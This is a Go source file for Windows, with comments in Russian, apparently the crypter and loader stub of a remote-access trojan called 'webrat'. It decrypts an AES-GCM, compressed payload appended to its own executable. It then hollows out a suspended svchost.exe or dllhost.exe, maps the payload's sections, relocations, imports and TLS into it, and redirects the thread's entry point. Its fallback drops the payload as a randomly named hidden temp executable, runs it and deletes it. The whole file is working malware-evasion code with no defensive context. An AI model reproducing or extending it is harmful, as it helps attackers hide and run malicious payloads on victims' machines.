//go:build windows

package main

import (
	"bytes"
	"compress/flate"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

// joined=1 — внутри лежит склейка со вторым файлом, её надо запускать файлом
var joined = "0"
var rid = ""

// host — в какой системный процесс хеллоуим, выбирается на сборке
var host = "svchost.exe"

const (
	footerLen = 69
	footerMag = "WRCRYPT1"
)

var (
	k32 = syscall.NewLazyDLL("kernel32.dll")
	ntd = syscall.NewLazyDLL("ntdll.dll")

	pCreateProcessW           = k32.NewProc("CreateProcessW")
	pVirtualAllocEx           = k32.NewProc("VirtualAllocEx")
	pVirtualProtectEx         = k32.NewProc("VirtualProtectEx")
	pWriteProcessMemory       = k32.NewProc("WriteProcessMemory")
	pReadProcessMemory        = k32.NewProc("ReadProcessMemory")
	pGetThreadContext         = k32.NewProc("GetThreadContext")
	pSetThreadContext         = k32.NewProc("SetThreadContext")
	pResumeThread             = k32.NewProc("ResumeThread")
	pTerminateProcess         = k32.NewProc("TerminateProcess")
	pWaitForSingleObject      = k32.NewProc("WaitForSingleObject")
	pGetExitCodeThread        = k32.NewProc("GetExitCodeThread")
	pCreateRemoteThread       = k32.NewProc("CreateRemoteThread")
	pLoadLibraryA             = k32.NewProc("LoadLibraryA")
	pGetProcAddress           = k32.NewProc("GetProcAddress")
	pGetModuleHandleA         = k32.NewProc("GetModuleHandleA")
	pCloseHandle              = k32.NewProc("CloseHandle")
	pTlsAlloc                 = k32.NewProc("TlsAlloc")
	pNtQueryInformationThread = ntd.NewProc("NtQueryInformationThread")
)

const (
	createSuspended = 0x00000004
	memCommit       = 0x1000
	memReserve      = 0x2000
	pageRW          = 0x04
	pageRWX         = 0x40
	pageRX          = 0x20
	contextFull     = 0x0010001F
	ctxRdx          = 0x88
	ctxRsp          = 0x98
	ctxRip          = 0xF8
)

type startupInfoW struct {
	Cb            uint32
	_             *uint16
	Desktop       *uint16
	Title         *uint16
	X             uint32
	Y             uint32
	XSize         uint32
	YSize         uint32
	XCountChars   uint32
	YCountChars   uint32
	FillAttribute uint32
	Flags         uint32
	ShowWindow    uint16
	CbReserved2   uint16
	_             *byte
	StdInput      uintptr
	StdOutput     uintptr
	StdError      uintptr
}

type processInfo struct {
	hProcess uintptr
	hThread  uintptr
	pid      uint32
	tid      uint32
}

type threadBasic struct {
	exitStatus    uint32
	_             uint32
	tebBase       uintptr
	uniqueProcess uintptr
	uniqueThread  uintptr
	affinityMask  uintptr
	priority      uint32
	basePriority  uint32
}

func dbg(msg string) {
	dir := filepath.Join(os.TempDir(), "webrat")
	if os.MkdirAll(dir, 0o755) != nil {
		return
	}
	f, err := os.OpenFile(filepath.Join(dir, "crypt.log"), os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
	if err != nil {
		return
	}
	defer f.Close()
	fmt.Fprintf(f, "%s %s\n", time.Now().Format("15:04:05"), msg)
}

func randName(n int) string {
	b := make([]byte, n)
	rand.Read(b)
	return hex.EncodeToString(b)
}

func selfPath() string {
	if p, err := os.Executable(); err == nil && p != "" {
		return p
	}
	if len(os.Args) > 0 {
		if p, err := filepath.Abs(os.Args[0]); err == nil {
			return p
		}
	}
	return ""
}

// loadSelf — читает свой файл, забирает оверлей и снимает конверт.
// вызывать строго до hollowing, пока процесс ещё сам файл.
// режимы: 0 — только сжатие, 1 — сжатие + aes-gcm, 2 — без упаковки
func loadSelf() ([]byte, byte, error) {
	p := selfPath()
	if p == "" {
		return nil, 0, fmt.Errorf("нет своего пути")
	}
	f, err := os.Open(p)
	if err != nil {
		return nil, 0, err
	}
	defer f.Close()
	st, err := f.Stat()
	if err != nil {
		return nil, 0, err
	}
	size := st.Size()
	if size < footerLen+64 {
		return nil, 0, fmt.Errorf("мал файл")
	}

	ft := make([]byte, footerLen)
	if _, err := f.ReadAt(ft, size-footerLen); err != nil {
		return nil, 0, err
	}
	if string(ft[0:8]) != footerMag {
		return nil, 0, fmt.Errorf("нет футера")
	}

	off := int64(binary.LittleEndian.Uint64(ft[8:16]))
	n := int64(binary.LittleEndian.Uint64(ft[16:24]))
	mode := ft[68]
	if off <= 0 || n <= 0 || off+n > size {
		return nil, 0, fmt.Errorf("битый футер")
	}

	ct := make([]byte, n)
	if _, err := f.ReadAt(ct, off); err != nil {
		return nil, 0, err
	}

	if mode != 1 {
		return ct, mode, nil
	}

	block, err := aes.NewCipher(ft[24:56])
	if err != nil {
		return nil, 0, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, 0, err
	}
	pt, err := gcm.Open(nil, ft[56:68], ct, nil)
	if err != nil {
		return nil, 0, err
	}
	return pt, mode, nil
}

func unpack(b []byte) ([]byte, error) {
	r := flate.NewReader(bytes.NewReader(b))
	defer r.Close()
	var out bytes.Buffer
	if _, err := io.Copy(&out, r); err != nil {
		return nil, err
	}
	return out.Bytes(), nil
}

func u16(b []byte, o int) uint16 { return *(*uint16)(unsafe.Pointer(&b[o])) }
func u32(b []byte, o int) uint32 { return *(*uint32)(unsafe.Pointer(&b[o])) }
func u64(b []byte, o int) uint64 { return *(*uint64)(unsafe.Pointer(&b[o])) }

func wr(h uintptr, addr uintptr, data []byte) bool {
	if len(data) == 0 {
		return true
	}
	var n uintptr
	r, _, _ := pWriteProcessMemory.Call(h, addr, uintptr(unsafe.Pointer(&data[0])), uintptr(len(data)), uintptr(unsafe.Pointer(&n)))
	return r != 0
}

func rd(h uintptr, addr uintptr, n int) []byte {
	buf := make([]byte, n)
	var got uintptr
	r, _, _ := pReadProcessMemory.Call(h, addr, uintptr(unsafe.Pointer(&buf[0])), uintptr(n), uintptr(unsafe.Pointer(&got)))
	if r == 0 {
		return nil
	}
	return buf[:got]
}

func readPtr(h uintptr, addr uintptr) uintptr {
	b := rd(h, addr, 8)
	if len(b) < 8 {
		return 0
	}
	return uintptr(u64(b, 0))
}

func utf16At(h uintptr, addr uintptr, max int) string {
	b := rd(h, addr, max)
	if len(b) == 0 {
		return ""
	}
	var sb strings.Builder
	for i := 0; i+1 < len(b); i += 2 {
		c := u16(b, i)
		if c == 0 {
			break
		}
		sb.WriteRune(rune(c))
	}
	return sb.String()
}

// ищем модуль в загруженных у процесса, идём по PEB->Ldr
func findModule(h uintptr, peb uintptr, name string) uintptr {
	ldr := readPtr(h, peb+0x18)
	if ldr == 0 {
		return 0
	}
	head := ldr + 0x10
	cur := readPtr(h, head)
	for i := 0; i < 512 && cur != 0 && cur != head; i++ {
		base := readPtr(h, cur+0x30)
		if base != 0 {
			us := rd(h, cur+0x58, 16)
			if len(us) == 16 {
				l := int(u16(us, 0))
				buf := readPtr(h, cur+0x60)
				if buf != 0 && l > 0 && l < 512 {
					n := utf16At(h, buf, l)
					if strings.EqualFold(n, name) {
						return base
					}
				}
			}
		}
		cur = readPtr(h, cur)
	}
	return 0
}

// runMem — разбирает PE, кладёт его в системный процесс и передаёт управление точке входа
func runMem(img []byte) (err error) {
	defer func() {
		if r := recover(); r != nil {
			err = fmt.Errorf("паника: %v", r)
		}
	}()

	if len(img) < 0x200 || u16(img, 0) != 0x5A4D {
		return fmt.Errorf("не MZ")
	}
	elfanew := int(u32(img, 0x3C))
	if elfanew <= 0 || elfanew+0x108 > len(img) || u32(img, elfanew) != 0x4550 {
		return fmt.Errorf("не PE")
	}
	opt := elfanew + 24
	if u16(img, opt) != 0x20B {
		return fmt.Errorf("не pe32+")
	}

	entry := u32(img, opt+16)
	imageBase := uintptr(u64(img, opt+24))
	sizeOfImage := u32(img, opt+56)
	sizeOfHeaders := u32(img, opt+60)
	optSize := u32(img, elfanew+20)
	numSections := int(u16(img, elfanew+6))

	dirOff := opt + 112
	impRva := u32(img, dirOff+8)
	relRva := u32(img, dirOff+40)
	relSize := u32(img, dirOff+44)
	tlsRva := u32(img, dirOff+72)

	if sizeOfImage == 0 || int(sizeOfHeaders) > len(img) {
		return fmt.Errorf("битые заголовки")
	}

	exe := filepath.Join(os.Getenv("SystemRoot"), "System32", host)
	if _, e := os.Stat(exe); e != nil {
		exe = filepath.Join(os.Getenv("SystemRoot"), "System32", "dllhost.exe")
	}
	cmdW, _ := syscall.UTF16FromString(exe)

	var si startupInfoW
	si.Cb = uint32(unsafe.Sizeof(si))
	var pi processInfo
	r, _, e := pCreateProcessW.Call(0, uintptr(unsafe.Pointer(&cmdW[0])), 0, 0, 0,
		createSuspended, 0, 0, uintptr(unsafe.Pointer(&si)), uintptr(unsafe.Pointer(&pi)))
	if r == 0 {
		return fmt.Errorf("CreateProcess: %v", e)
	}
	ok := false
	defer func() {
		if !ok {
			pTerminateProcess.Call(pi.hProcess, 1)
		}
		pCloseHandle.Call(pi.hThread)
		pCloseHandle.Call(pi.hProcess)
	}()

	// контекст: узнаём PEB
	cbuf := make([]byte, 1264)
	off := 0
	if uintptr(unsafe.Pointer(&cbuf[0]))%16 != 0 {
		off = 8
	}
	ctx := cbuf[off : off+1232]
	*(*uint32)(unsafe.Pointer(&ctx[48])) = contextFull
	if r, _, e := pGetThreadContext.Call(pi.hThread, uintptr(unsafe.Pointer(&ctx[0]))); r == 0 {
		return fmt.Errorf("GetThreadContext: %v", e)
	}
	peb := uintptr(u64(ctx, ctxRdx))
	if peb == 0 {
		return fmt.Errorf("нет PEB")
	}
	rsp := uintptr(u64(ctx, ctxRsp))

	var tbi threadBasic
	var ret uintptr
	pNtQueryInformationThread.Call(pi.hThread, 0, uintptr(unsafe.Pointer(&tbi)), unsafe.Sizeof(tbi), uintptr(unsafe.Pointer(&ret)))
	teb := tbi.tebBase

	// образ
	base, _, _ := pVirtualAllocEx.Call(pi.hProcess, 0, uintptr(sizeOfImage), memCommit|memReserve, pageRWX)
	if base == 0 {
		return fmt.Errorf("VirtualAllocEx")
	}

	hdrs := img[:sizeOfHeaders]
	if !wr(pi.hProcess, base, hdrs) {
		return fmt.Errorf("запись заголовков")
	}

	secOff := opt + int(optSize)
	for i := 0; i < numSections; i++ {
		s := secOff + i*40
		if s+40 > len(img) {
			break
		}
		vsz := u32(img, s+8)
		va := u32(img, s+12)
		rsz := u32(img, s+16)
		raw := u32(img, s+20)
		if rsz == 0 || raw+rsz > uint32(len(img)) {
			continue
		}
		if vsz == 0 {
			vsz = rsz
		}
		chunk := img[raw : raw+rsz]
		if uint32(len(chunk)) > vsz {
			chunk = chunk[:vsz]
		}
		if !wr(pi.hProcess, base+uintptr(va), chunk) {
			return fmt.Errorf("запись секции %d", i)
		}
	}

	// релокации
	if relRva != 0 && relSize > 0 {
		delta := int64(base) - int64(imageBase)
		if delta != 0 {
			for p := relRva; p+8 <= relRva+relSize; {
				pageRva := u32(img, int(p))
				blockSize := u32(img, int(p+4))
				if blockSize < 8 {
					break
				}
				n := int((blockSize - 8) / 2)
				for k := 0; k < n; k++ {
					e := u16(img, int(p+8)+k*2)
					typ := e >> 12
					ofs := int(e & 0x0FFF)
					at := base + uintptr(pageRva) + uintptr(ofs)
					switch typ {
					case 0:
					case 3:
						b := rd(pi.hProcess, at, 4)
						if len(b) == 4 {
							wr(pi.hProcess, at, []byte{byte(uint32(int64(u32(b, 0))+delta)), byte(uint32(int64(u32(b, 0))+delta) >> 8), byte(uint32(int64(u32(b, 0))+delta) >> 16), byte(uint32(int64(u32(b, 0))+delta) >> 24)})
						}
					case 10:
						b := rd(pi.hProcess, at, 8)
						if len(b) == 8 {
							v := uint64(int64(u64(b, 0)) + delta)
							wr(pi.hProcess, at, (*[8]byte)(unsafe.Pointer(&v))[:])
						}
					}
				}
				p += blockSize
			}
		}
	}

	// импорт
	if impRva != 0 {
		kernName, _ := syscall.BytePtrFromString("kernel32.dll")
		kh, _, _ := pGetModuleHandleA.Call(uintptr(unsafe.Pointer(kernName)))
		if kh == 0 {
			return fmt.Errorf("нет kernel32")
		}
		loadLib := pLoadLibraryA.Addr()

		for d := impRva; ; d += 20 {
			if int(d+20) > len(img) {
				break
			}
			nameRva := u32(img, int(d)+12)
			if nameRva == 0 {
				break
			}
			dllName := cstr(img, int(nameRva))
			if dllName == "" {
				break
			}

			// грузим dll внутрь процесса через удалённый поток
			nb := append([]byte(dllName), 0)
			nameAddr, _, _ := pVirtualAllocEx.Call(pi.hProcess, 0, uintptr(len(nb)), memCommit|memReserve, pageRW)
			if nameAddr == 0 {
				return fmt.Errorf("alloc имени %s", dllName)
			}
			wr(pi.hProcess, nameAddr, nb)
			var tid uint32
			th, _, _ := pCreateRemoteThread.Call(pi.hProcess, 0, 0, loadLib, nameAddr, 0, uintptr(unsafe.Pointer(&tid)))
			if th == 0 {
				return fmt.Errorf("remote LoadLibrary %s", dllName)
			}
			pWaitForSingleObject.Call(th, 25000)
			var code uintptr
			pGetExitCodeThread.Call(th, uintptr(unsafe.Pointer(&code)))
			pCloseHandle.Call(th)
			if code == 0 {
				return fmt.Errorf("не загрузился %s", dllName)
			}

			childBase := findModule(pi.hProcess, peb, dllName)
			if childBase == 0 {
				return fmt.Errorf("нет базы %s в процессе", dllName)
			}
			lb, _, _ := pLoadLibraryA.Call(uintptr(unsafe.Pointer(&nb[0])))
			localBase := uintptr(lb)

			oft := u32(img, int(d))
			ft := u32(img, int(d)+16)
			if oft == 0 {
				oft = ft
			}
			for k := 0; ; k++ {
				if int(oft)+k*8+8 > len(img) {
					break
				}
				thunk := u64(img, int(oft)+k*8)
				if thunk == 0 {
					break
				}
				var fn uintptr
				if thunk&0x8000000000000000 != 0 {
					fn, _, _ = pGetProcAddress.Call(localBase, uintptr(thunk&0xFFFF))
				} else {
					fnName := cstr(img, int(u32(img, int(oft)+k*8))+2)
					if fnName == "" {
						break
					}
					nb2, _ := syscall.BytePtrFromString(fnName)
					fn, _, _ = pGetProcAddress.Call(localBase, uintptr(unsafe.Pointer(nb2)))
				}
				if fn == 0 {
					continue
				}
				addr := childBase + (fn - localBase)
				wr(pi.hProcess, base+uintptr(ft)+uintptr(k)*8, (*[8]byte)(unsafe.Pointer(&addr))[:])
			}
		}
	}

	// TLS: свой слот, данные в процесс
	if tlsRva != 0 && teb != 0 {
		rawStart := int(tlsRva)
		if rawStart+40 <= len(img) {
			rawSize := u32(img, rawStart+12)
			zeroFill := u32(img, rawStart+16)
			idxPtr := uintptr(u64(img, rawStart+24))
			blk, _, _ := pVirtualAllocEx.Call(pi.hProcess, 0, uintptr(rawSize+zeroFill+16), memCommit|memReserve, pageRW)
			if blk != 0 {
				if rawSize > 0 && rawStart+40+int(rawSize) <= len(img) {
					wr(pi.hProcess, blk, img[rawStart+40:rawStart+40+int(rawSize)])
				}
				idx, _, _ := pTlsAlloc.Call()
				if idx != 0xFFFFFFFF {
					idx8 := uint64(idx)
					wr(pi.hProcess, base+idxPtr, (*[8]byte)(unsafe.Pointer(&idx8))[:])
					tlsArr := readPtr(pi.hProcess, teb+0x58)
					if tlsArr != 0 {
						blk8 := uint64(blk)
						wr(pi.hProcess, tlsArr+uintptr(idx)*8, (*[8]byte)(unsafe.Pointer(&blk8))[:])
					}
				}
			}
		}
	}

	// PEB.ImageBaseAddress — чтобы os.Executable и GetModuleHandle(nil) видели образ
	ib := uint64(base)
	wr(pi.hProcess, peb+0x10, (*[8]byte)(unsafe.Pointer(&ib))[:])

	// точка входа, стек хоста оставляем
	rip := base + uintptr(entry)
	*(*uint64)(unsafe.Pointer(&ctx[ctxRip])) = uint64(rip)
	*(*uint64)(unsafe.Pointer(&ctx[ctxRsp])) = uint64(rsp)
	if r, _, e := pSetThreadContext.Call(pi.hThread, uintptr(unsafe.Pointer(&ctx[0]))); r == 0 {
		return fmt.Errorf("SetThreadContext: %v", e)
	}

	var old uint32
	pResumeThread.Call(pi.hThread, uintptr(unsafe.Pointer(&old)))

	pVirtualProtectEx.Call(pi.hProcess, base, uintptr(sizeOfImage), pageRX, 0)
	ok = true
	dbg("hollow ok, rid=" + rid + ", host=" + host)
	return nil
}

func cstr(b []byte, o int) string {
	if o <= 0 || o >= len(b) {
		return ""
	}
	e := o
	for e < len(b) && b[e] != 0 {
		e++
	}
	if e == o {
		return ""
	}
	return string(b[o:e])
}

func runFile(img []byte) error {
	dir := filepath.Join(os.TempDir(), "wr_"+randName(6))
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return err
	}
	p := filepath.Join(dir, randName(8)+".exe")
	if err := os.WriteFile(p, img, 0o755); err != nil {
		return err
	}
	cc := exec.Command(p)
	cc.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	if err := cc.Start(); err != nil {
		return err
	}
	time.Sleep(2500 * time.Millisecond)
	os.Remove(p)
	os.Remove(dir)
	dbg("file mode, rid=" + rid)
	return nil
}

func main() {
	raw, mode, err := loadSelf()
	if err != nil {
		dbg("оверлей: " + err.Error())
		return
	}
	img := raw
	if mode != 2 {
		img, err = unpack(raw)
		if err != nil {
			dbg("распаковка: " + err.Error())
			return
		}
	}
	if joined == "1" {
		runFile(img)
		return
	}
	if err := runMem(img); err == nil {
		return
	} else {
		dbg("mem: " + err.Error())
	}
	runFile(img)
}
